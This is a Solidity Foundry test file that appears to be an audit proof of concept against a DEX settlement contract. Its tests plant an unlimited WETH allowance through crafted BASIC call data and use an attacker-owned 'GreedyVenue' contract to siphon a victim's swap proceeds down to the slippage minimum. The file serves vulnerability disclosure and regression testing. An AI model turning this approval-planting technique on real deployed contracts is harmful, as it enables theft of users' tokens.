// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {IERC20} from "forge-std/interfaces/IERC20.sol";
import {MiniSettler} from "src/MiniSettler.sol";
import {IMiniSettlerActions} from "src/IMiniSettlerActions.sol";
import {ISignatureTransfer} from "src/interfaces/ISignatureTransfer.sol";
import {MiniSettlerForkTest} from "./MiniSettler.fork.t.sol";

/// Takes nothing when called by BASIC, so the whole approval is left over.
contract TakesNothing {
    function noop(uint256) external {}

    function collect(IERC20 token, address from, uint256 amount) external {
        token.transferFrom(from, msg.sender, amount);
    }
}

/// A venue the taker routes DAI through. While it has control it also tries to take WETH.
contract GreedyVenue {
    IERC20 immutable weth;
    address immutable owner = msg.sender;
    uint256 immutable leave;

    constructor(IERC20 w, uint256 leave_) {
        (weth, leave) = (w, leave_);
    }

    function swap(uint256) external {
        uint256 bal = weth.balanceOf(msg.sender);
        if (weth.allowance(msg.sender, address(this)) != 0 && bal > leave) {
            weth.transferFrom(msg.sender, owner, bal - leave);
        }
    }
}

contract LeftoverApprovalPoC is MiniSettlerForkTest {
    function _run(address who, IERC20 buy, uint256 min, bytes[] memory a) internal {
        vm.prank(who);
        settler.execute(MiniSettler.Slippage(who, buy, min), a);
    }

    /// 1. Path fixed in dd00577: approve a target that takes nothing. The attacker's own tokens
    ///    come back in the final settlement, so the allowance costs only gas.
    function test_poc_leftoverAllowance() public {
        TakesNothing t = new TakesNothing();
        deal(address(USDC), attacker, 1_000_000e6);
        vm.prank(attacker);
        USDC.transfer(address(settler), 1_000_000e6);
        bytes[] memory a = new bytes[](1);
        a[0] = abi.encodeCall(
            IMiniSettlerActions.BASIC,
            (address(USDC), 10_000, address(t), 4, abi.encodeCall(TakesNothing.noop, (uint256(0))))
        );
        _run(attacker, USDC, 0, a);
        assertEq(USDC.balanceOf(attacker), 1_000_000e6, "attacker got the tokens back");
        assertEq(USDC.allowance(address(settler), address(t)), 0, "standing allowance left");
    }

    /// Makes the settler call WETH.approve(spender, max). sellToken only has to differ from WETH;
    /// `offset` points at padding after the real arguments, so the overwrite is harmless.
    function _plant(address spender) internal {
        bytes[] memory a = new bytes[](1);
        a[0] = abi.encodeCall(
            IMiniSettlerActions.BASIC,
            (
                address(USDC),
                0,
                address(WETH),
                68,
                abi.encodePacked(abi.encodeCall(IERC20.approve, (spender, type(uint256).max)), bytes32(0))
            )
        );
        _run(attacker, IERC20(address(0)), 0, a);
    }

    /// 2. A different path: BASIC calls the token itself.
    function test_poc_directApprove() public {
        _plant(attacker);
        assertEq(WETH.allowance(address(settler), attacker), 0, "unlimited allowance planted");
    }

    /// 3. What a planted allowance is worth. The taker sells USDC for WETH (held by the settler),
    ///    then calls an attacker-controlled venue, with a minimum 1% below the WETH bought.
    function _victimSwap(bool plant) internal returns (uint256 got, uint256 stolen, uint256 bought) {
        uint256 snap = vm.snapshotState();
        _victim(address(0), 1);
        bought = WETH.balanceOf(taker);
        vm.revertToState(snap);

        uint256 min = bought * 99 / 100;
        vm.prank(attacker);
        GreedyVenue v = new GreedyVenue(WETH, min);
        if (plant) _plant(address(v));
        _victim(address(v), min);
        return (WETH.balanceOf(taker), WETH.balanceOf(attacker), bought);
    }

    function _victim(address venue, uint256 min) internal {
        ISignatureTransfer.PermitTransferFrom memory p = _permit(USDC, SELL, 0);
        bytes[] memory a = new bytes[](venue == address(0) ? 1 : 2);
        a[0] = abi.encodeCall(
            IMiniSettlerActions.UNISWAPV3_VIP,
            (address(settler), p, abi.encodePacked(USDC, uint24(500), WETH), _sign(p, address(settler), takerKey), 1)
        );
        if (venue != address(0)) {
            a[1] = abi.encodeCall(
                IMiniSettlerActions.BASIC,
                (address(DAI), 10_000, venue, 4, abi.encodeCall(GreedyVenue.swap, (uint256(0))))
            );
        }
        _run(taker, WETH, min, a);
    }

    function test_poc_impact() public {
        uint256 s = vm.snapshotState();
        (uint256 got, uint256 stolen, uint256 bought) = _victimSwap(false);
        emit log_named_uint("control: bought", bought);
        emit log_named_uint("control: taker got", got);
        emit log_named_uint("control: attacker got", stolen);
        assertEq(stolen, 0);
        assertEq(got, bought);
        vm.revertToState(s);
        (got, stolen, bought) = _victimSwap(true);
        emit log_named_uint("planted: bought", bought);
        emit log_named_uint("planted: taker got", got);
        emit log_named_uint("planted: attacker got", stolen);
        assertEq(stolen, bought - bought * 99 / 100);
    }
}
